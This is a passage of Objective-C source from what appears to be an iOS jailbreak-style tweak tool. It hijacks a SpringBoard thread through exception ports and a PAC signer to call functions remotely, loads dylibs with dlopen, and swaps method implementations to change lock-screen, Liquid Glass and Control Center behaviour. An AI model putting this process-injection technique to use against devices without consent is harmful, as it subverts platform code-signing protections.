        options->enabled ? 1 : 0, zoomScale, targetClass2, oldImp2,
        sourceImp);
    NSError *dylibError = nil;
    BOOL dylibLoaded = NO;
    if (options->ios18AppAnimation) {
        dylibLoaded = RCDuoLoadAnimationDylib(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, mallocFn, setjmpFn, @"SBAnim.dylib",
                @"SB_DYLIB", logger, &dylibError);
        if (!dylibLoaded) {
            RCLog(logger, @"RC DUO WALLPAPER_ZOOM dylib load failed error=%@",
                  dylibError.localizedDescription);
        } else {
            NSError *envError = nil;
            if (!RCDuoSetTargetEnvironment(
                    signer, targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, mallocFn, setjmpFn,
                    "RCDUO_SB_GENIE_DISABLED",
                    options->ios18AppAnimation ? "1" : "0", logger,
                    &envError)) {
                RCLog(logger, @"RC DUO WALLPAPER_ZOOM env failed error=%@",
                      envError.localizedDescription);
            }
        }
    } else {
        RCLog(logger,
              @"RC DUO WALLPAPER_ZOOM dylib skipped ios18_animation=0");
    }
    RCLog(logger,
        @"RC DUO WALLPAPER_ZOOM ios18_animation=%d dylib_loaded=%d",
        options->ios18AppAnimation ? 1 : 0, dylibLoaded ? 1 : 0);
    if (progress) progress(3);
#undef RC_ZOOM_MSG
    return YES;
}

static BOOL RCDuoApplyCoverSheetGlassSettings(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    BOOL disableIconFlyIn, BOOL fullGlass,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "_setjmp");
    uint64_t objcGetClassFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_getClass");
    uint64_t dlopenFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "dlopen");
    uint64_t classGetClassMethodFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "class_getClassMethod");
    uint64_t glassTintFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "UIViewGlassSetTintAmount");
    if (!objcMsgSend || !mallocFn || !setjmpFn || !objcGetClassFn ||
        !dlopenFn || !classGetClassMethodFn ||
        (fullGlass && !glassTintFn)) {
        if (error) *error = RCError(232,
            @"cover-sheet or Liquid Glass remote call targets were unavailable");
        return NO;
    }

    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t numberClass = RCDuoClass(signer, "NSNumber");
    if (!stringClass || !numberClass) {
        if (error) *error = RCError(233,
            @"cover-sheet Foundation classes were unavailable");
        return NO;
    }

    char blob[0x800] = {0};
    size_t blobLen = 0;
    size_t offSettingsClass = 0;
    size_t offTransitionsKey = 0, offIconsKey = 0;
    size_t offSettingsPath = 0, offDBSClass = 0;
    size_t childKeyOffsets[4] = {0};
    static const char *const childKeys[] = {
        "sameWallpaperInitialTransitionSettings",
        "sameWallpaperSubsequentTransitionSettings",
        "differentWallpaperInitialTransitionSettings",
        "differentWallpaperSubsequentTransitionSettings",
    };
#define RC_CS_APPEND(offsetVar, value) do { size_t _len = strlen(value) + 1; if (blobLen + _len > sizeof(blob)) { if (error) *error = RCError(234, @"cover-sheet string table overflow"); return NO; } (offsetVar) = blobLen; memcpy(blob + blobLen, (value), _len); blobLen += _len; } while (0)
    RC_CS_APPEND(offSettingsClass, "CSLockScreenDomain");
    RC_CS_APPEND(offTransitionsKey, "coverSheetTransitionsSettings");
    RC_CS_APPEND(offIconsKey, "iconsFlyIn");
    for (size_t index = 0;
         index < sizeof(childKeys) / sizeof(childKeys[0]); ++index) {
        RC_CS_APPEND(childKeyOffsets[index], childKeys[index]);
    }
    if (fullGlass) {
        RC_CS_APPEND(offSettingsPath,
            "/System/Library/PrivateFrameworks/Settings/DisplayAndBrightnessSettings.framework/DisplayAndBrightnessSettings");
        RC_CS_APPEND(offDBSClass, "DBSLiquidGlassController");
    }
#undef RC_CS_APPEND

    uint64_t mallocArgs[1] = {sizeof(blob)};
    uint64_t result = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0,
            &result, logger, error, @"cs-malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) {
        if (error) *error = RCError(235,
            @"cover-sheet target buffer allocation failed");
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, blob, blobLen, logger,
            error, @"cs-spill")) return NO;
    if (progress) progress(1);

#define RC_CS_MSG(receiver_, selector_, count_, a1_, a2_, a3_, a4_, out_) RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, (receiver_), (selector_), (count_), (a1_), (a2_), (a3_), (a4_), (out_), logger, error)
    uint64_t transitionsKey = 0, iconsKey = 0;
    uint64_t numberZero = 0, numberOne = 0;
    if (!RC_CS_MSG(stringClass, "stringWithUTF8String:", 1,
                   buffer + offTransitionsKey, 0, 0, 0, &transitionsKey) ||
        !transitionsKey ||
        !RC_CS_MSG(stringClass, "stringWithUTF8String:", 1,
                   buffer + offIconsKey, 0, 0, 0, &iconsKey) || !iconsKey ||
        !RC_CS_MSG(numberClass, "numberWithInteger:", 1, 0, 0, 0, 0,
                   &numberZero) || !numberZero ||
        !RC_CS_MSG(numberClass, "numberWithInteger:", 1, 1, 0, 0, 0,
                   &numberOne) || !numberOne) {
        if (error) *error = RCError(236,
            @"cover-sheet keys or numbers were unavailable");
        return NO;
    }

    uint64_t settingsClassArgs[1] = {buffer + offSettingsClass};
    uint64_t settingsClass = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClassFn, settingsClassArgs, 1,
            NULL, 0, &settingsClass, logger, error,
            @"cs-settings-class")) return NO;
    if (!settingsClass) {
        if (error) *error = RCError(241,
            @"CSLockScreenDomain was unavailable in SpringBoard");
        return NO;
    }

    uint64_t rootSettingsSelector = RCDuoSelector(signer, "rootSettings");
    if (!rootSettingsSelector) {
        if (error) *error = RCError(241,
            @"rootSettings selector translation failed");
        return NO;
    }
    uint64_t rootMethodArgs[2] = {settingsClass, rootSettingsSelector};
    uint64_t rootMethod = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, classGetClassMethodFn, rootMethodArgs, 2,
            NULL, 0, &rootMethod, logger, error,
            @"cs-root-method")) return NO;
    if (!rootMethod) {
        if (error) *error = RCError(241,
            @"CSLockScreenDomain does not respond to rootSettings");
        return NO;
    }

    uint64_t lockScreenSettings = 0;
    if (!RC_CS_MSG(settingsClass, "rootSettings", 0, 0, 0, 0, 0,
                   &lockScreenSettings) || !lockScreenSettings) {
        if (error && !*error) *error = RCError(242,
            @"CSLockScreenDomain rootSettings was nil");
        return NO;
    }
    uint64_t transitions = 0;
    if (!RC_CS_MSG(lockScreenSettings, "valueForKey:", 1, transitionsKey,
                   0, 0, 0, &transitions) || !transitions) {
        if (error && !*error) *error = RCError(237,
            @"coverSheetTransitionsSettings was nil");
        return NO;
    }

    uint64_t iconValue = disableIconFlyIn ? numberZero : numberOne;
    unsigned updatedChildren = 0;
    for (size_t index = 0;
         index < sizeof(childKeys) / sizeof(childKeys[0]); ++index) {
        uint64_t childKey = 0, child = 0;
        if (!RC_CS_MSG(stringClass, "stringWithUTF8String:", 1,
                       buffer + childKeyOffsets[index], 0, 0, 0,
                       &childKey) || !childKey) {
            if (error && !*error) *error = RCError(236,
                @"cover-sheet child key string creation failed");
            return NO;
        }
        if (!RC_CS_MSG(transitions, "valueForKey:", 1, childKey, 0, 0, 0,
                       &child)) return NO;
        if (!child) continue;
        if (!RC_CS_MSG(child, "setValue:forKey:", 2, iconValue, iconsKey,
                       0, 0, NULL)) {
            if (error && !*error) *error = RCError(238,
                @"cover-sheet iconsFlyIn update failed");
            return NO;
        }
        ++updatedChildren;
    }
    if (!updatedChildren) {
        if (error) *error = RCError(238,
            @"no cover-sheet transition settings were available");
        return NO;
    }

    if (fullGlass) {
        uint64_t dlopenArgs[2] = {buffer + offSettingsPath, 2};
        uint64_t handle = 0;
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, dlopenFn, dlopenArgs, 2, NULL, 0,
                &handle, logger, error, @"cs-settings-dlopen")) return NO;

        uint64_t classArgs[1] = {buffer + offDBSClass};
        uint64_t dbsClass = 0;
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcGetClassFn, classArgs, 1,
                NULL, 0, &dbsClass, logger, error,
                @"cs-dbs-class")) return NO;
        if (!dbsClass) {
            if (error) *error = RCError(239,
                @"DBSLiquidGlassController was unavailable in SpringBoard");
            return NO;
        }

        uint64_t setter = RCDuoSelector(signer, "setGlassLegibilitySetting:");
        if (!setter) {
            if (error) *error = RCError(239,
                @"setGlassLegibilitySetting: selector translation failed");
            return NO;
        }
        uint64_t methodArgs[2] = {dbsClass, setter};
        uint64_t setterMethod = 0;
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, classGetClassMethodFn, methodArgs, 2,
                NULL, 0, &setterMethod, logger, error,
                @"cs-dbs-method")) return NO;
        if (!setterMethod) {
            if (error) *error = RCError(239,
                @"DBSLiquidGlassController does not respond to setGlassLegibilitySetting:");
            return NO;
        }
        if (!RC_CS_MSG(dbsClass, "setGlassLegibilitySetting:", 1, 0,
                       0, 0, 0, NULL)) {
            if (error && !*error) *error = RCError(240,
                @"glass legibility setting update failed");
            return NO;
        }

        uint64_t tintArgs[1] = {numberZero};
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, glassTintFn, tintArgs, 1, NULL, 0,
                NULL, logger, error, @"cs-glass-tint")) return NO;
    }

    RCLog(logger,
        @"RC DUO COVER_SHEET PASS settings_class=0x%016llx settings=0x%016llx transitions=0x%016llx icons_flyin=%d children=%u full_glass=%d",
        settingsClass, lockScreenSettings, transitions,
        disableIconFlyIn ? 0 : 1, updatedChildren, fullGlass ? 1 : 0);
#undef RC_CS_MSG
    return YES;
}

static BOOL RCDuoLoadAnimationDylib(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t mallocFn, uint64_t setjmpFn, NSString *dylibName,
    NSString *logTag, krw_log_block_t logger, NSError **error) {
    NSString *path = [[[NSBundle mainBundle] privateFrameworksPath]
        stringByAppendingPathComponent:dylibName];
    if (!path || ![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        RCLog(logger, @"RC DUO %@ FAIL error=dylib missing path=%@", logTag,
              path);
        return NO;
    }
    const char *pathBytes = path.UTF8String;
    size_t pathLength = strlen(pathBytes) + 1;
    uint64_t buffer = 0;
    uint64_t mallocArgs[1] = { pathLength };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0,
            &buffer, logger, error, @"cc-dylib-buffer") || !buffer) {
        RCLog(logger, @"RC DUO %@ FAIL error=buffer allocation", logTag);
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, setjmpFn, buffer, pathBytes, pathLength,
        logger, error, @"cc-dylib-path")) {
        RCLog(logger, @"RC DUO %@ FAIL error=string write", logTag);
        return NO;
    }
    uint64_t dlopenFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "dlopen");
    if (!dlopenFn) {
        RCLog(logger, @"RC DUO %@ FAIL error=dlopen symbols", logTag);
        return NO;
    }
    uint64_t handle = 0;
    uint64_t dlopenArgs[2] = { buffer, RTLD_NOW };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, dlopenFn, dlopenArgs, 2, NULL, 0,
            &handle, logger, error, @"cc-dylib-dlopen") || !handle) {
        NSString *detail = nil;
        uint64_t dlerrorFn = (uint64_t)(uintptr_t)dlsym(
            RTLD_DEFAULT, "dlerror");
        uint64_t errorString = 0;
        if (dlerrorFn &&
            RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, dlerrorFn, NULL, 0, NULL, 0,
                &errorString, logger, NULL, @"cc-dylib-dlerror")) {
            detail = RCDuoReadTargetCString(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, errorString, logger);
        }
        uint64_t controlHandle = 0;
        static const char *const controlPath = "/usr/lib/libobjc.A.dylib";
        if (buffer && strlen(controlPath) + 1 <= pathLength) {
            NSError *controlWriteError = nil;
            if (RCDuoWriteTargetBytes(
                    signer, targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, setjmpFn, buffer, controlPath,
                    strlen(controlPath) + 1, logger, &controlWriteError,
                    @"cc-dylib-control-path")) {
                uint64_t controlArgs[2] = {buffer, RTLD_NOW};
                (void)RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, dlopenFn, controlArgs, 2, NULL, 0,
                    &controlHandle, logger, NULL, @"cc-dylib-control-dlopen");
            }
        }
        RCLog(logger,
              @"RC DUO %@ FAIL error=dlopen handle=0x%016llx control=0x%016llx detail=%@",
              logTag, handle, controlHandle,
              detail.length ? detail : @"(unavailable)");
        return NO;
    }
    RCLog(logger, @"RC DUO %@ PASS path=%@ handle=0x%016llx", logTag,
          path, handle);
    return YES;
}

static void RCDuoApplyControlCenterAnimations(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    krw_log_block_t logger) {
    NSError *ccError = nil;
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "_setjmp");
    uint64_t classGetClassMethodFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "class_getClassMethod");
    uint64_t classGetInstanceMethodFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "class_getInstanceMethod");
    uint64_t methodGetImplementationFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "method_getImplementation");
    uint64_t methodSetImplementationFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "method_setImplementation");
    if (!objcMsgSend || !mallocFn || !setjmpFn ||
        !classGetClassMethodFn || !classGetInstanceMethodFn ||
        !methodGetImplementationFn || !methodSetImplementationFn) {
        RCLog(logger, @"RC DUO CC_ANIM FAIL error=remote symbols unavailable");
        return;
    }

    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t applicationClass = RCDuoClass(signer, "UIApplication");
    if (!stringClass || !applicationClass) {
        RCLog(logger, @"RC DUO CC_ANIM FAIL error=Foundation classes unavailable");
        return;
    }
    uint64_t ccuiClass = RCDuoClass(signer, "CCUIMainViewController");
    uint64_t statusBarClass = RCDuoClass(
        signer, "CCUIOverlayStatusBarPresentationProvider");
    uint64_t slideUpClass = RCDuoClass(
        signer, "CCUIOverlaySlideUpPresentationProvider");
    uint64_t baseProviderClass = RCDuoClass(
        signer, "CCUIOverlayPresentationProvider");
    uint64_t transitionClass = RCDuoClass(
        signer, "CCUIOverlayTransitionState");
    uint64_t defaultsClass = RCDuoClass(
        signer, "CCUIControlCenterDefaults");
    if (!defaultsClass) defaultsClass = RCDuoClass(
        signer, "CCUIOverlayDefaults");
    if (!defaultsClass) defaultsClass = RCDuoClass(
        signer, "CCUIControlCenterSettings");
    RCLog(logger,
        @"RC DUO CC_ANIM classes main=0x%016llx status=0x%016llx slide=0x%016llx base=0x%016llx transition=0x%016llx defaults=0x%016llx",
        ccuiClass, statusBarClass, slideUpClass, baseProviderClass,
        transitionClass, defaultsClass);

    const char *keyNames[8] = {
        "backgroundView", "materialView", "presentationProvider",
        "viewProvider", "metricsProvider", "overlayBackgroundView",
        "mainViewController", "viewController",
    };
    uint64_t keyOffsets[8] = {0};
    size_t totalBytes = 0;
    for (int i = 0; i < 8; i++) {
        keyOffsets[i] = totalBytes;
        totalBytes += strlen(keyNames[i]) + 1;
    }
    uint64_t buffer = 0;
    uint64_t mallocArgs[1] = { totalBytes };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, mallocArgs, 1, NULL, 0,
            &buffer, logger, &ccError, @"cc-buffer") || !buffer) {
        RCLog(logger, @"RC DUO CC_ANIM FAIL error=buffer allocation");
        return;
    }
    for (int i = 0; i < 8; i++) {
        if (!RCDuoWriteTargetBytes(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, setjmpFn, buffer + keyOffsets[i],
                keyNames[i], strlen(keyNames[i]) + 1, logger, &ccError,
                @"cc-key")) {
            RCLog(logger, @"RC DUO CC_ANIM FAIL error=key write");
            return;
        }
    }
    uint64_t keys[8] = {0};
    for (int i = 0; i < 8; i++) {
        if (!RCDuoRemoteMessage(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, stringClass,
                "stringWithUTF8String:", 1, buffer + keyOffsets[i], 0, 0, 0,
                &keys[i], logger, &ccError) || !keys[i]) {
            RCLog(logger, @"RC DUO CC_ANIM FAIL error=key string");
            return;
        }
    }

#define RC_CC_MSG(receiver_, selector_, count_, a1_, a2_, a3_, a4_, out_) \
    RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions, \
        exceptionPort, pending, pendingActive, objcMsgSend, (receiver_), \
        (selector_), (count_), (a1_), (a2_), (a3_), (a4_), (out_), \
        logger, &ccError)

    uint64_t mainVC = 0;
    if (ccuiClass) {
        uint64_t app = 0, windows = 0, windowCount = 0;
        if (RC_CC_MSG(applicationClass, "sharedApplication", 0,
                0, 0, 0, 0, &app) && app &&
            RC_CC_MSG(app, "windows", 0, 0, 0, 0, 0, &windows) && windows &&
            RC_CC_MSG(windows, "count", 0, 0, 0, 0, 0, &windowCount)) {
            uint64_t queue[128] = {0};
            int head = 0, tail = 0;
            if (windowCount > 32) windowCount = 32;
            for (uint64_t i = 0; i < windowCount && tail < 128; i++) {
                uint64_t window = 0, root = 0;
                if (RC_CC_MSG(windows, "objectAtIndex:", 1,
                        i, 0, 0, 0, &window) && window &&
                    RC_CC_MSG(window, "rootViewController", 0,
                        0, 0, 0, 0, &root) && root) {
                    queue[tail++] = root;
                }
            }
            for (int depth = 0; depth < 4 && head < tail && !mainVC;
                 depth++) {
                int levelEnd = tail;
                while (head < levelEnd && !mainVC) {
                    uint64_t candidate = queue[head++];
                    uint64_t isKind = 0;
                    if (RC_CC_MSG(candidate, "isKindOfClass:", 1,
                            ccuiClass, 0, 0, 0, &isKind) && isKind) {
                        mainVC = candidate;
                        break;
                    }
                    uint64_t presented = 0;
                    if (RC_CC_MSG(candidate, "presentedViewController", 0,
                            0, 0, 0, 0, &presented) && presented &&
                        tail < 128) {
                        queue[tail++] = presented;
                    }
                    uint64_t children = 0;
                    if (RC_CC_MSG(candidate, "childViewControllers", 0,
                            0, 0, 0, 0, &children) && children) {
                        uint64_t childCount = 0;
                        if (RC_CC_MSG(children, "count", 0,
                                0, 0, 0, 0, &childCount)) {
                            if (childCount > 16) childCount = 16;
                            for (uint64_t i = 0;
                                 i < childCount && tail < 128; i++) {
                                uint64_t child = 0;
                                if (RC_CC_MSG(children, "objectAtIndex:", 1,
                                        i, 0, 0, 0, &child) && child) {
                                    queue[tail++] = child;
                                }
                            }
                        }
                    }
                }
            }
        }
    }
    if (!mainVC) {
        uint64_t controllerClass = RCDuoClass(signer, "CCUIController");
        if (controllerClass) {
            uint64_t controller = 0;
            if (RC_CC_MSG(controllerClass, "sharedInstance", 0,
                    0, 0, 0, 0, &controller) && controller) {
                RC_CC_MSG(controller, "valueForKey:", 1,
                    keys[6], 0, 0, 0, &mainVC);
                if (!mainVC) {
                    RC_CC_MSG(controller, "valueForKey:", 1,
                        keys[7], 0, 0, 0, &mainVC);
                }
            }
        }
    }

    uint64_t currentProvider = 0;
    if (mainVC) {
        RC_CC_MSG(mainVC, "valueForKey:", 1,
            keys[2], 0, 0, 0, &currentProvider);
    }
    uint64_t providerReplaced = 0;
    BOOL isStatusProvider = NO;
    BOOL isSlideProvider = NO;
    uint64_t newProvider = 0;
    BOOL newProviderInit = NO;
    if (statusBarClass) {
        uint64_t isStatus = 0;
        if (currentProvider &&
            RC_CC_MSG(currentProvider, "isKindOfClass:", 1,
                statusBarClass, 0, 0, 0, &isStatus) && isStatus) {
            isStatusProvider = YES;
            /* Already the status-bar provider. */
        } else {
            if (RC_CC_MSG(statusBarClass, "alloc", 0,
                    0, 0, 0, 0, &newProvider) && newProvider) {
                uint64_t initialized = 0;
                if (RC_CC_MSG(newProvider, "init", 0,
                        0, 0, 0, 0, &initialized) && initialized) {
                    newProvider = initialized;
                    newProviderInit = YES;
                    uint64_t viewProvider = 0, metricsProvider = 0;
                    if (currentProvider) {
                        RC_CC_MSG(currentProvider, "valueForKey:", 1,
                            keys[3], 0, 0, 0, &viewProvider);
                        RC_CC_MSG(currentProvider, "valueForKey:", 1,
                            keys[4], 0, 0, 0, &metricsProvider);
                    }
                    if (!viewProvider) viewProvider = mainVC;
                    if (!metricsProvider) metricsProvider = mainVC;
                    if (viewProvider) {
                        RC_CC_MSG(newProvider, "setValue:forKey:", 2,
                            viewProvider, keys[3], 0, 0, NULL);
                    }
                    if (metricsProvider) {
                        RC_CC_MSG(newProvider, "setValue:forKey:", 2,
                            metricsProvider, keys[4], 0, 0, NULL);
                    }
                    if (mainVC) {
                        RC_CC_MSG(mainVC, "setValue:forKey:", 2,
                            newProvider, keys[2], 0, 0, NULL);
                        uint64_t verifyProvider = 0;
                        RC_CC_MSG(mainVC, "valueForKey:", 1,
                            keys[2], 0, 0, 0, &verifyProvider);
                        providerReplaced =
                            (verifyProvider == newProvider) ? 1 : 0;
                    }
                }
            }
        }
    }
    if (currentProvider && slideUpClass) {
        uint64_t isSlide = 0;
        if (RC_CC_MSG(currentProvider, "isKindOfClass:", 1,
                slideUpClass, 0, 0, 0, &isSlide) && isSlide) {
            isSlideProvider = YES;
        }
    }

    uint64_t providerClass = statusBarClass ? statusBarClass :
        (slideUpClass ? slideUpClass : baseProviderClass);
    uint64_t isPanIMP = 0;
    if (providerClass) {
        uint64_t isPanSel = RCDuoSelector(
            signer, "isPanDismissalAvailable");
        if (isPanSel) {
            uint64_t method = 0;
            uint64_t args[2] = { providerClass, isPanSel };
            if (RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, classGetInstanceMethodFn, args, 2,
                    NULL, 0, &method, logger, &ccError,
                    @"cc-is-pan-method") && method) {
                uint64_t margs[1] = { method };
                RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, methodGetImplementationFn, margs, 1,
                    NULL, 0, &isPanIMP, logger, &ccError, @"cc-is-pan-imp");
            }
        }
    }
    BOOL hookTransition = NO;
    if (0 && isPanIMP && transitionClass) {
        uint64_t sel = RCDuoSelector(
            signer, "isSignificantTransitionFrom:to:");
        if (sel) {
            uint64_t method = 0;
            uint64_t args[2] = { transitionClass, sel };
            if (RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive,
                    classGetClassMethodFn, args, 2, NULL, 0, &method,
                    logger, &ccError, @"cc-transition-method") && method) {
                uint64_t margs[2] = { method, isPanIMP };
                RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive,
                    methodSetImplementationFn, margs, 2, NULL, 0, NULL,
                    logger, &ccError, @"cc-transition-hook");
                hookTransition = YES;
            }
        }
    }
    BOOL hookPrimary = NO;
    if (0 && statusBarClass) {
        uint64_t primarySel = RCDuoSelector(
            signer, "animationBatchForTransitionState:previousTransitionState:gestureVelocity:");
        uint64_t secondarySel = RCDuoSelector(
            signer, "secondaryAnimationBatchForTransitionState:previousTransitionState:gestureVelocity:");
        if (primarySel && secondarySel) {
            uint64_t primaryMethod = 0, secondaryMethod = 0;
            uint64_t primaryArgs[2] = { statusBarClass, primarySel };
            if (RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive,
                    classGetInstanceMethodFn, primaryArgs, 2, NULL, 0,
                    &primaryMethod, logger, &ccError,
                    @"cc-primary-method") && primaryMethod) {
                uint64_t secondaryArgs[2] = { statusBarClass, secondarySel };
                if (RCDuoRemoteDispatch(
                        signer, targetThread, targetOriginalOptions,
                        exceptionPort, pending, pendingActive,
                        classGetInstanceMethodFn, secondaryArgs, 2, NULL, 0,
                        &secondaryMethod, logger, &ccError,
                        @"cc-secondary-method") && secondaryMethod) {
                    uint64_t secondaryIMP = 0;
                    uint64_t impArgs[1] = { secondaryMethod };
                    if (RCDuoRemoteDispatch(
                            signer, targetThread, targetOriginalOptions,
                            exceptionPort, pending, pendingActive,
                            methodGetImplementationFn, impArgs, 1, NULL, 0,
                            &secondaryIMP, logger, &ccError,
                            @"cc-secondary-imp") && secondaryIMP) {
                        uint64_t hookArgs[2] = {
                            primaryMethod, secondaryIMP
                        };
                        if (RCDuoRemoteDispatch(
                                signer, targetThread, targetOriginalOptions,
                                exceptionPort, pending, pendingActive,
                                methodSetImplementationFn, hookArgs, 2,
                                NULL, 0, NULL, logger, &ccError,
                                @"cc-primary-hook")) {
                            hookPrimary = YES;
                        }
                    }
                }
            }
        }
    }

    uint64_t activeProvider = providerReplaced ? newProvider : currentProvider;
    uint64_t providerView = 0;
    uint64_t providerMetrics = 0;
    uint64_t providerViewBefore = 0;
    uint64_t providerMetricsBefore = 0;
    if (activeProvider) {
        RC_CC_MSG(activeProvider, "valueForKey:", 1,
            keys[3], 0, 0, 0, &providerViewBefore);
        providerView = providerViewBefore;
        if (!providerView && mainVC) {
            RC_CC_MSG(activeProvider, "setValue:forKey:", 2,
                mainVC, keys[3], 0, 0, NULL);
            RC_CC_MSG(activeProvider, "valueForKey:", 1,
                keys[3], 0, 0, 0, &providerView);
        }
        RC_CC_MSG(activeProvider, "valueForKey:", 1,
            keys[4], 0, 0, 0, &providerMetricsBefore);
        providerMetrics = providerMetricsBefore;
    }
    uint64_t mainBackground = 0;
    if (mainVC) {
        RC_CC_MSG(mainVC, "valueForKey:", 1,
            keys[5], 0, 0, 0, &mainBackground);
        if (!mainBackground) {
            RC_CC_MSG(mainVC, "valueForKey:", 1,
                keys[0], 0, 0, 0, &mainBackground);
        }
    }

    /*
     * The status-bar provider is the Control Center provider; the main VC
     * already invokes both its primary and secondary batches. Global
     * transition/primary hooks duplicated those batches and disturbed the
     * status bar, so they are disabled. The provider's viewProvider and
     * metricsProvider are read so the log can show the current wiring.
     * Only viewProvider is linked when missing; writing metricsProvider on
     * the active status-bar provider made SpringBoard respring, so it is
     * left to the system. 27.0.1 has no overlayBackgroundView property on
     * the provider; that property belongs to the main view controller.
     */

    RCLog(logger,
        @"RC DUO CC_ANIM PASS main=0x%016llx provider=0x%016llx replaced=%d new_provider=0x%016llx init=%d is_status=%d is_slide=%d transition_hook=%d primary_hook=%d view_before=0x%016llx view_after=0x%016llx metrics_before=0x%016llx metrics_after=0x%016llx main_bg=0x%016llx",
        mainVC, currentProvider, providerReplaced ? 1 : 0,
        newProvider, newProviderInit ? 1 : 0,
        isStatusProvider ? 1 : 0, isSlideProvider ? 1 : 0,
        hookTransition ? 1 : 0, hookPrimary ? 1 : 0,
        providerViewBefore, providerView,
        providerMetricsBefore, providerMetrics, mainBackground);
    (void)RCDuoLoadAnimationDylib(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, mallocFn, setjmpFn, @"CCAnim.dylib",
        @"CC_DYLIB", logger, &ccError);
#undef RC_CC_MSG
}

static BOOL RCDuoApplyGlassCleanup(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    const RCDuoGlassCleanupOptions *options, void (^progress)(NSInteger),
    krw_log_block_t logger, NSError **error) {
    if (!options) {
        if (error) *error = RCError(220,
            @"glass cleanup options were missing");
        return NO;
    }
    BOOL disableIconFlyIn = options->disableNotificationIconFlyIn;
    BOOL fullGlass = options->fullBloodedGlass;
    BOOL hasGlassWork = options->removeRingShadow || options->removeHighlights ||
        disableIconFlyIn || fullGlass;
    if (hasGlassWork) {
        if (!RCDuoApplyCoverSheetGlassSettings(
                signer, targetThread, targetOriginalOptions, exceptionPort,
